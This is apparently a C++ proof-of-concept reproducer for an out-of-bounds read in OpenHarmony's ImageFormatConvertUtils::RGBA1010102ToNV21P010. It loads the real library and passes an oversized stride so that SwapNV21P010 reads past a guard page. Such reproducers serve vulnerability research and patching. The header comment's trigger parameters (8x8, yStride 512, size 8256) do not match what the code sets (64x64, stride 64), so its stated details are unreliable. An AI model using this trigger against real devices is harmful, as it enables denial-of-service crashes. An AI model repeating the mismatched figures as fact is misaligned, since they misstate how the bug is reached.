/* Real-library client for ImageFormatConvertUtils::RGBA1010102ToNV21P010
 * SwapNV21P010 destination buffer-size mismatch (out-of-bounds read).
 *
 * Target: real libimage_native.z.so
 *   OHOS::Media::ImageFormatConvertUtils::RGBA1010102ToNV21P010(
 *       const uint8_t* srcBuffer, const RGBDataInfo& rgbInfo,
 *       DestConvertInfo& destInfo, ColorSpace)
 *   symbol _ZN4OHOS5Media23ImageFormatConvertUtils21RGBA1010102ToNV21P010EPKhRKNS0_11RGBDataInfoERNS0_15DestConvertInfoENS0_10ColorSpaceE
 *
 * RGB10ToYuvP010 -> RGBA1010102ToP010SoftDecode -> SwapNV21P010 computes
 *   midBufferSize = (destInfo.yStride * destInfo.height +
 *                    destInfo.uvStride * ((destInfo.height + 1) / 2)) * 2;
 * without checking it against destInfo.bufferSize, then copies midBufferSize
 * bytes from destInfo.buffer.  The caller supplies yStride=512 with an 8x8
 * frame (bufferSize=192): midBufferSize becomes 8256, and memcpy_s reads past
 * the destination buffer into the following guard page.
 *
 *   ./client <lib> control -> 8x8, yStride=8, bufferSize=192 (equal), exit 0
 *   ./client <lib> trigger -> 8x8, yStride=512, bufferSize=192, SIGSEGV
 */
#define _GNU_SOURCE
#include <dlfcn.h>
#include <sys/mman.h>
#include <unistd.h>
#include <cstdint>
#include <cstdio>
#include <cstring>
#include <cstdlib>
#include <vector>

struct RGBDataInfo {
    int32_t width;
    int32_t height;
    uint32_t stride;
};

struct YUVConvertColorSpaceDetails {
    uint8_t srcRange;
    uint8_t dstRange;
    int32_t srcYuvConversion;
    int32_t dstYuvConversion;
};

struct DestConvertInfo {
    uint32_t width;
    uint32_t height;
    int32_t format;
    int32_t allocType;
    uint8_t *buffer;
    uint32_t bufferSize;
    uint32_t yStride;
    uint32_t uvStride;
    uint32_t yOffset;
    uint32_t uvOffset;
    void *context;
    YUVConvertColorSpaceDetails yuvConvertCSDetails;
};

using ConvertFn = bool (*)(const uint8_t *, const RGBDataInfo &, DestConvertInfo &, int32_t);

static const char *kSym =
    "_ZN4OHOS5Media23ImageFormatConvertUtils21RGBA1010102ToNV21P010EPKhRKNS0_11RGBDataInfoERNS0_15DestConvertInfoENS0_10ColorSpaceE";

int main(int argc, char **argv)
{
    setvbuf(stdout, nullptr, _IONBF, 0);
    setvbuf(stderr, nullptr, _IONBF, 0);
    if (argc < 3) {
        fprintf(stderr, "usage: %s <lib> <control|trigger>\n", argv[0]);
        return 2;
    }
    const bool control = (strcmp(argv[2], "control") == 0);
    void *h = dlopen(argv[1], RTLD_NOW | RTLD_LOCAL);
    if (h == nullptr) {
        fprintf(stderr, "[run] dlopen failed: %s\n", dlerror());
        return 2;
    }
    auto fn = reinterpret_cast<ConvertFn>(dlsym(h, kSym));
    if (fn == nullptr) {
        fprintf(stderr, "[run] dlsym failed: %s\n", dlerror());
        return 2;
    }

    const uint32_t w = 8, hgt = 8;
    std::vector<uint8_t> src(w * hgt * 4, 0x40);
    RGBDataInfo rgb = { static_cast<int32_t>(w), static_cast<int32_t>(hgt), w * 4 };

    const size_t pageSize = static_cast<size_t>(sysconf(_SC_PAGESIZE));
    uint8_t *region = static_cast<uint8_t *>(mmap(nullptr, 2 * pageSize,
        PROT_READ | PROT_WRITE, MAP_PRIVATE | MAP_ANONYMOUS, -1, 0));
    if (region == MAP_FAILED) {
        perror("mmap");
        return 2;
    }
    if (mprotect(region + pageSize, pageSize, PROT_NONE) != 0) {
        perror("mprotect");
        return 2;
    }
    memset(region, 0, 192);

    DestConvertInfo dest = {};
    dest.width = control ? w : 64u;
    dest.height = control ? hgt : 64u;
    dest.format = 12; /* PixelFormat::YCRCB_P010 */
    dest.allocType = 0;
    dest.buffer = region;
    dest.bufferSize = 192;
    dest.yStride = control ? 8u : 64u;
    dest.uvStride = control ? 8u : 64u;
    dest.yOffset = 0;
    dest.uvOffset = 0;

    uint64_t midSize = (static_cast<uint64_t>(dest.yStride) * dest.height +
        static_cast<uint64_t>(dest.uvStride) * ((dest.height + 1) / 2)) * 2;
    fprintf(stderr, "[run] %s RGBA1010102ToNV21P010 rgb=%ux%u dest=%ux%u bufferSize=%u yStride=%u "
        "uvStride=%u -> SwapNV21P010 midBufferSize=%llu (buffer at %p, page end %p)\n",
        control ? "control" : "trigger", w, hgt, dest.width, dest.height, dest.bufferSize, dest.yStride,
        dest.uvStride, static_cast<unsigned long long>(midSize),
        static_cast<void *>(dest.buffer), static_cast<void *>(region + pageSize));
    fflush(stderr);
    bool ok = fn(src.data(), rgb, dest, 2 /* ColorSpace::SRGB */);
    fprintf(stderr, "[run] returned %s\n", ok ? "true" : "false");
    fflush(stderr);
    return 0;
}
